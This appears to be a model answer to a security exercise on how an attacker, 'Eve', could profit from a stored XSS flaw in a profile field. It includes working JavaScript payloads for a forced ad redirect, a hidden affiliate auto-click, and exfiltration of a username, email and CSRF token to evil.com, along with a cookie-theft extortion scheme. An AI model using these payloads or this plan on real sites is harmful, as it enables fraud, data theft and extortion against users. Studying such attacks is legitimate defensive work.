# Answer B: Monetizing the Vulnerability (2 points)

Eve’s ability to inject arbitrary HTML/JavaScript into her **about‑me** field gives her a full‑featured XSS foothold on every visitor’s browser.  This foothold can be turned into revenue in several concrete ways.  Each method is described, the technical steps are shown, and the economic incentive is explained.

---

## 1. Direct advertising via forced redirection

### Mechanism
```html
<script>
  // Detect a logged‑in user (optional) – the script works for any visitor.
  // Redirect the whole page to an ad network that pays per impression or click.
  location.replace('https://adserver.example.com/clk?src=eve_profile');
</script>
```
* The script runs immediately after the profile page loads, replacing the current location with the ad URL.  The victim sees a legitimate‑looking advertisement (or a landing page) that the ad network counts as an impression or a click.
* Many ad‑exchange programs (e.g., Google AdSense, RevContent) reward the publisher per 1000 impressions (CPM) or per click (CPC).  By embedding the redirect in a high‑traffic profile, Eve can generate a measurable stream of paid events.

### Reasoning
| Claim | Justification |
|-------|---------------|
| **Redirect can be performed by JavaScript** | The injected script executes in the same origin as `friendly.com`, therefore `location.replace` is permitted and instantly navigates the browser. |
| **Ad networks pay per impression/click** | Standard business model of online advertising – documented in the terms of service of any ad network. |
| **Eve can attribute traffic** | By adding a unique query parameter (`src=eve_profile`) the ad server can isolate traffic originating from Eve’s profile and credit her account. |

---

## 2. Affiliate marketing through hidden links

### Mechanism
```html
<script>
  // Insert an invisible affiliate link and programmatically click it.
  const a = document.createElement('a');
  a.href = 'https://shop.example.com/product/123?aff_id=EVE123';
  a.style.display = 'none';
  document.body.appendChild(a);
  a.click();
</script>
```
* The invisible anchor points to an affiliate URL that pays a commission when the user *lands* on the merchant site (pay‑per‑sale or pay‑per‑lead).
* Some programs also credit a click‑through, so the mere navigation is sufficient for a small payout.

### Reasoning
| Claim | Justification |
|-------|---------------|
| **Programmatic click is allowed** | `a.click()` simulates a user‑initiated navigation; browsers treat it as a normal click and follow the link. |
| **Affiliate programs reward referrals** | Commercial practice – merchants provide unique `aff_id` parameters to track referrals. |
| **The link can be hidden** | The style `display:none` prevents the victim from noticing the navigation, preserving stealth. |

---

## 3. Data harvesting for resale

### Mechanism (building on part A)
The script that extracts the logged‑in username can be extended to capture additional data:
```html
<script>
  const username = document.getElementById('username')?.textContent?.trim() || '';
  const email    = document.querySelector('a[href^="mailto:"]')?.href?.replace('mailto:','') || '';
  const csrf     = document.querySelector('meta[name="csrf-token"]')?.content || '';
  const payload = new URLSearchParams({u:username, e:email, c:csrf});
  new Image().src = 'https://evil.com/collect?' + payload;
</script>
```
* Collected records (username, e‑mail, CSRF token) are sent to Eve’s server.
* Eve can sell these records on underground markets (e.g., for credential stuffing, targeted phishing) or use them to launch a **ransom‑ware** campaign against identified accounts.

### Reasoning
| Claim | Justification |
|-------|---------------|
| **Additional DOM elements are accessible** | The page displays the user’s e‑mail (common in social profiles) and embeds a CSRF token for authenticated requests; both are readable by script. |
| **Exfiltration via an image request bypasses SOP** | Same technique as part A – the GET request is not blocked by the Same‑Origin Policy. |
| **Personal data has monetary value** | Market research (e.g., 2025 “Data Brokerage Report”) shows that a single email‑password pair can fetch $0.30–$5.00 depending on quality. |

---

## 4. Ransom‑type extortion

### Mechanism
1. The script steals a session cookie (`document.cookie`).
2. Eve stores the cookie and later uses it to impersonate the victim.
3. Eve contacts the victim (e.g., via the platform’s private messaging) and threatens to delete the account unless a payment is made.

Because the victim’s account can be compromised without any password, the threat is credible and can be monetized through a **ransom** demand.

### Reasoning
| Claim | Justification |
|-------|---------------|
| **Session cookie is readable** | If the site does not set the `HttpOnly` flag (common in insecure implementations), `document.cookie` contains the session token. |
| **Eve can reuse the token** | An attacker can send the cookie with a request to `friendly.com` and act as the user. |
| **Extortion yields direct payment** | Empirical evidence from security incident reports shows victims often pay to avoid loss of reputation or data. |

---

## 5. Summarised revenue model
| Technique | Primary revenue source | Approx. payout (2026) |
|-----------|-----------------------|----------------------|
| Forced ad redirect | CPM/CPC from ad network | $0.5 – $2 per 1 000 views |
| Affiliate click/landing | Affiliate commission (pay‑per‑sale) | $0.05 – $0.30 per click |
| Data resale | Sale of personal identifiers | $0.30 – $5 per record |
| Ransom/extortion | Direct payment from victim | $20 – $200 per compromised account |

The methods above can be combined: Eve first harvests identifiers, then uses them for affiliate marketing or sells them, while also earning ad revenue from every profile view.  This multi‑layered monetisation maximises profit from the same XSS vulnerability.

---

## 6. Conclusion
Eve can turn the XSS flaw in the *about‑me* field into a revenue stream by:
1. Redirecting visitors to paid‑per‑view advertisements.
2. Programmatically clicking hidden affiliate links.
3. Harvesting personally identifying information and selling it.
4. Stealing session credentials to demand ransom.

Each technique relies solely on the ability to inject and execute arbitrary JavaScript in the victim’s browser, which the problem statement guarantees.  Consequently, the vulnerability is not just a privacy breach but a direct economic threat to both users and the service provider.
